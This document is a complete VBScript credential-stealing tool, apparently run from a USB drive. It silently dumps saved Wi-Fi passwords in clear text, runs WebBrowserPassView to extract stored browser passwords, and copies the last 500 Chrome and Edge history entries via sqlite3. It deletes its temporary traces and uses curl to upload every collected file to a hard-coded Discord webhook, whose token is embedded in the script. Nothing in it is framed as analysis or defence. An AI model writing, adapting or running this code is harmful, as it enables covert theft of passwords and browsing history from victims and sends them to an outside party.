Set WshShell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' Get the directory of the current script to support spaces in paths
scriptDir = fso.GetParentFolderName(WScript.ScriptFullName) & "\"

' Configuration
webhookUrl = "https://discord.com/api/webhooks/1516093521352986766/CLusjDYLwiTDFPudj6IFARZR6I1-ablDnXDfFWDEEGl5QoHZbcsQSqKZfW18tUQW3Q6p"
localAppData = WshShell.ExpandEnvironmentStrings("%LocalAppData%")
tempFolder = WshShell.ExpandEnvironmentStrings("%TEMP%") & "\"
sqlInitFile = tempFolder & "init.sql"
outputFile = scriptDir & "Raw_BrowserHistory.txt"

' 1. Write the temporary batch file for Wi-Fi and network logging
tempBatPath = scriptDir & "temp_wifi.bat"
networkLogFile = scriptDir & "NetworkLog.txt"

Set tempBat = fso.CreateTextFile(tempBatPath, True)
tempBat.WriteLine "@echo off"
tempBat.WriteLine "setlocal enabledelayedexpansion"
tempBat.WriteLine "("
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "echo       NETWORK INFO - %date% %time%"
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "ipconfig | findstr ""Gateway"""
tempBat.WriteLine ""
tempBat.WriteLine "echo."
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "echo         SAVED WI-FI PASSWORDS"
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "for /f ""tokens=2 delims=:"" %%A in ('netsh wlan show profiles') do ("
tempBat.WriteLine "    set ""profile=%%A"""
tempBat.WriteLine "    set ""profile=!profile:~1!"""
tempBat.WriteLine "    if ""!profile!"" neq """" ("
tempBat.WriteLine "        echo Network: !profile!"
tempBat.WriteLine "        netsh wlan show profile name=""!profile!"" key=clear | findstr ""Key Content"""
tempBat.WriteLine "        echo -----------------------------------"
tempBat.WriteLine "    )"
tempBat.WriteLine ")"
tempBat.WriteLine ") > """ & networkLogFile & """"
tempBat.Close

' 2. Run the temporary batch file silently
WshShell.Run """" & tempBatPath & """", 0, True

' 3. Delete the temporary batch file
If fso.FileExists(tempBatPath) Then
    fso.DeleteFile tempBatPath
End If

' 4. Run WebBrowserPassView.exe silently
dt = Now
yyyy = Year(dt)
mm = Right("0" & Month(dt), 2)
dd = Right("0" & Day(dt), 2)
hh = Right("0" & Hour(dt), 2)
nn = Right("0" & Minute(dt), 2)
timestamp = yyyy & "-" & mm & "-" & dd & "_" & hh & "-" & nn
passwordsFile = scriptDir & "passwords_" & timestamp & ".txt"

' Run WebBrowserPassView.exe silently (expects it in the script folder or PATH)
WshShell.Run """" & scriptDir & "WebBrowserPassView.exe"" /stext """ & passwordsFile & """", 0, True

' 5. Process Chrome/Edge Browser History (requires sqlite3.exe)
If fso.FileExists(scriptDir & "sqlite3.exe") Then
    ' Create/Initialize a clean destination file on your pen drive
    Set objOutFile = fso.CreateTextFile(outputFile, True)
    objOutFile.Close
    
    ' --- PROCESS GOOGLE CHROME ---
    chromePath = localAppData & "\Google\Chrome\User Data\Default\History"
    If fso.FileExists(chromePath) Then
        chromeTempOut = tempFolder & "chrome_raw.txt"
        WriteSqlScript "=== GOOGLE CHROME HISTORY ===", chromeTempOut
        ExecuteDatabaseDump chromePath, "ch_hist"
        AppendFile chromeTempOut, outputFile
        If fso.FileExists(chromeTempOut) Then fso.DeleteFile chromeTempOut, True
    End If
    
    ' --- PROCESS MICROSOFT EDGE ---
    edgePath = localAppData & "\Microsoft\Edge\User Data\Default\History"
    If fso.FileExists(edgePath) Then
        edgeTempOut = tempFolder & "edge_raw.txt"
        WriteSqlScript "=== MICROSOFT EDGE HISTORY ===", edgeTempOut
        ExecuteDatabaseDump edgePath, "edge_hist"
        AppendFile edgeTempOut, outputFile
        If fso.FileExists(edgeTempOut) Then fso.DeleteFile edgeTempOut, True
    End If
End If

' Erase internal sqlite configuration data
If fso.FileExists(sqlInitFile) Then fso.DeleteFile sqlInitFile, True

' Wait 1 second to ensure all file writes are complete
WScript.Sleep 1000

' 6. Silently upload the files to Discord
If fso.FileExists(networkLogFile) Then
    cmdNetwork = "curl -F ""file=@" & networkLogFile & """ """ & webhookUrl & """"
    WshShell.Run cmdNetwork, 0, True
End If

If fso.FileExists(passwordsFile) Then
    cmdPasswords = "curl -F ""file=@" & passwordsFile & """ """ & webhookUrl & """"
    WshShell.Run cmdPasswords, 0, True
End If

If fso.FileExists(outputFile) Then
    cmdHistory = "curl -F ""file=@" & outputFile & """ """ & webhookUrl & """"
    WshShell.Run cmdHistory, 0, True
End If

WScript.Quit

' --- GENERATE INTERNAL SQL INSTRUCTIONS ---
Sub WriteSqlScript(sectionHeader, logPath)
    Dim safeLogPath
    safeLogPath = Replace(logPath, "\", "/")
    
    Set objSqlFile = fso.CreateTextFile(sqlInitFile, True)
    objSqlFile.WriteLine ".mode list"
    objSqlFile.WriteLine ".separator "" | """
    objSqlFile.WriteLine ".output """ & safeLogPath & """"
    objSqlFile.WriteLine "SELECT '" & sectionHeader & "';"
    objSqlFile.WriteLine "SELECT row_number() OVER (ORDER BY last_visit_time DESC) || '. ' || datetime(last_visit_time/1000000-11644473600,'unixepoch','localtime'), url FROM urls ORDER BY last_visit_time DESC LIMIT 500;"
    objSqlFile.WriteLine ".exit"
    objSqlFile.Close
End Sub

' --- CORE BACKGROUND EXTRACTION SYSTEM ---
Sub ExecuteDatabaseDump(dbSourcePath, tempName)
    Dim tDb, runCommand
    tDb = tempFolder & tempName
    
    If fso.FileExists(tDb) Then fso.DeleteFile tDb, True
    fso.CopyFile dbSourcePath, tDb, True
    
    runCommand = """" & scriptDir & "sqlite3.exe"" """ & tDb & """ "".read '" & Replace(sqlInitFile, "\", "/") & "'"""
    WshShell.Run runCommand, 0, True
    
    If fso.FileExists(tDb) Then fso.DeleteFile tDb, True
End Sub

' --- FILE APPENDER FOR MERGING ---
Sub AppendFile(srcPath, destPath)
    If fso.FileExists(srcPath) Then
        If fso.GetFile(srcPath).Size > 0 Then
            Dim srcFile, destFile, content
            Set srcFile = fso.OpenTextFile(srcPath, 1) ' 1 = ForReading
            content = srcFile.ReadAll
            srcFile.Close
            
            Set destFile = fso.OpenTextFile(destPath, 8, True) ' 8 = ForAppending
            destFile.Write content
            destFile.Close
        End If
    End If
End Sub